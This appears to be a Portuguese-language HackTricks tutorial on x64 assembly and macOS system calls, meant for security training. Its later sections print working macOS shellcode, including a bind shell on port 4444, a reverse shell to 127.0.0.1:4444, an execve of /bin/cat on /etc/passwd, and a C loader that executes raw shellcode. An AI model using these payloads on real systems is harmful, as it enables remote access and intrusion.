# <span class="translation-source-anchor" id="introduction-to-x64"></span>Introdução ao x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Introdução ao x64**

x64, também conhecido como x86-64 ou AMD64, é a extensão de 64 bits da arquitetura do conjunto de instruções x86. Continua predominante na computação de desktops e servidores e é a arquitetura usada pelos Macs com processadores Intel; os Macs com Apple Silicon usam arm64. Os manuais de arquitetura da Intel definem os registradores, o conjunto de instruções e os modos de operação resumidos abaixo. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Registradores**

x64 expande a arquitetura x86, apresentando **16 registradores de uso geral** chamados `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` e de `r8` a `r15`. Cada um deles pode armazenar um valor de **64 bits** (8 bytes). Esses registradores também têm subregistradores de 32, 16 e 8 bits para compatibilidade e tarefas específicas.

1. **`rax`** - Tradicionalmente usado para **valores de retorno** de funções.
2. **`rbx`** - Frequentemente usado como **registrador base** para operações de memória.
3. **`rcx`** - Comumente usado para **contadores de loop**.
4. **`rdx`** - Usado em várias funções, incluindo operações aritméticas estendidas.
5. **`rbp`** - **Ponteiro base** do quadro da pilha.
6. **`rsp`** - **Ponteiro da pilha**, que acompanha o topo da pilha.
7. **`rsi`** e **`rdi`** - Usados como índices de **origem** e **destino** em operações com strings/memória.
8. **`r8`** a **`r15`** - Registradores adicionais de uso geral introduzidos no x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Convenção de chamada**

A convenção de chamada do x64 varia entre sistemas operacionais. Por exemplo:

- **Windows**: Os **quatro primeiros parâmetros** são passados nos registradores **`rcx`**, **`rdx`**, **`r8`** e **`r9`**. Os parâmetros adicionais são empilhados. O valor de retorno fica em **`rax`**.
- **System V (comumente usado em sistemas do tipo UNIX)**: Os **seis primeiros parâmetros inteiros ou ponteiros** são passados nos registradores **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, e **`r9`**. O valor de retorno também fica em **`rax`**.

Se a função tiver mais de seis entradas, **as demais serão passadas pela pilha**. **RSP**, o ponteiro da pilha, deve estar **alinhado a 16 bytes**, o que significa que o endereço apontado por ele deve ser divisível por 16 antes de qualquer chamada. Isso significa que, normalmente, precisaríamos garantir que RSP esteja devidamente alinhado no nosso shellcode antes de fazer uma chamada de função. No entanto, na prática, as chamadas de sistema funcionam muitas vezes mesmo quando esse requisito não é atendido.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convenção de chamada em Swift

Swift tem sua própria **convenção de chamada** que pode ser encontrada em [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Instruções comuns**

As instruções x64 têm um conjunto rico, mantendo a compatibilidade com instruções x86 anteriores e introduzindo novas.

- **`mov`**: **Mover** um valor de um **registrador** ou **local da memória** para outro.
  - Exemplo: `mov rax, rbx` — Move o valor de `rbx` para `rax`.
- **`push`** e **`pop`**: Empilhar ou desempilhar valores na/da **pilha**.
  - Exemplo: `push rax` — Empilha o valor em `rax` na pilha.
  - Exemplo: `pop rax` — Desempilha o valor do topo da pilha para `rax`.
- **`add`** e **`sub`**: operações de **adição** e **subtração** .
  - Exemplo: `add rax, rcx` — Soma os valores em `rax` e `rcx`, armazenando o resultado em `rax`.
- **`mul`** e **`div`**: operações de **multiplicação** e **divisão** . Observação: essas instruções têm comportamentos específicos em relação ao uso dos operandos.
- **`call`** e **`ret`**: Usadas para **chamar** funções e **retornar delas**.
- **`int`**: Usada para acionar uma **interrupção** de software. Por exemplo, `int 0x80` era usada para chamadas de sistema no Linux x86 de 32 bits.
- **`cmp`**: **Compara** dois valores e define as flags da CPU com base no resultado.
  - Exemplo: `cmp rax, rdx` — Compara `rax` com `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: instruções de **salto condicional** que alteram o fluxo de controle com base nos resultados de um `cmp` ou teste anterior.
  - Exemplo: após uma instrução `cmp rax, rdx`, `je label` — Salta para `label` se `rax` for igual a `rdx`.
- **`syscall`**: Usada para **chamadas de sistema** em alguns sistemas x64 (como Unix moderno).
- **`sysenter`**: Uma instrução otimizada de **chamada de sistema** em algumas plataformas.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prólogo de função**

1. **Empilhe o ponteiro de base antigo**: `push rbp` (salva o ponteiro de base do chamador)
2. **Mova o ponteiro de pilha atual para o ponteiro de base**: `mov rbp, rsp` (configura o novo ponteiro de base para a função atual)
3. **Alocar espaço na pilha para variáveis locais**: `sub rsp, <size>` (onde `<size>` é o número de bytes necessários)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epílogo da função**

1. **Mova o ponteiro de base atual para o ponteiro de pilha**: `mov rsp, rbp` (desaloca as variáveis locais)
2. **Retire da pilha o ponteiro de base antigo**: `pop rbp` (restaura o ponteiro de base do chamador)
3. **Retorne**: `ret` (retorna o controle ao chamador)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>chamadas de sistema

Há diferentes classes de chamadas de sistema; você pode [**encontrá-las aqui**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Em seguida, você pode encontrar o número de cada chamada de sistema [**neste URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Então, para chamar a chamada de sistema `open` (**5**) da **classe Unix/BSD** , você precisa somar: `0x2000000`

Assim, o número da chamada de sistema para chamar open seria `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Códigos de shell

Para compilar:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Para extrair os bytes:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Código C para testar o shellcode</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Os exemplos mínimos a seguir invocam `execve` usando a convenção de chamadas de sistema x86-64 do macOS:

Para ver a implementação correspondente para ARM64 e o código-fonte original do shellcode, consulte a [página de assembly básico para ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Ler com cat

O objetivo é executar `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`; portanto, o segundo argumento (x1) é um array de parâmetros (que, na memória, corresponde a uma pilha de endereços).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Invocar o comando com sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell bind

Vincular shell de [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) na **porta 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell reverso

Shell reverso de [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Shell reverso para **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Intel - Manuais para desenvolvedores de software das arquiteturas Intel 64 e IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - Shellcode Bind Shell TCP 4444 para macOS (sem nulos)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - Shellcode Reverse Shell 127.0.0.1:4444 para macOS](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
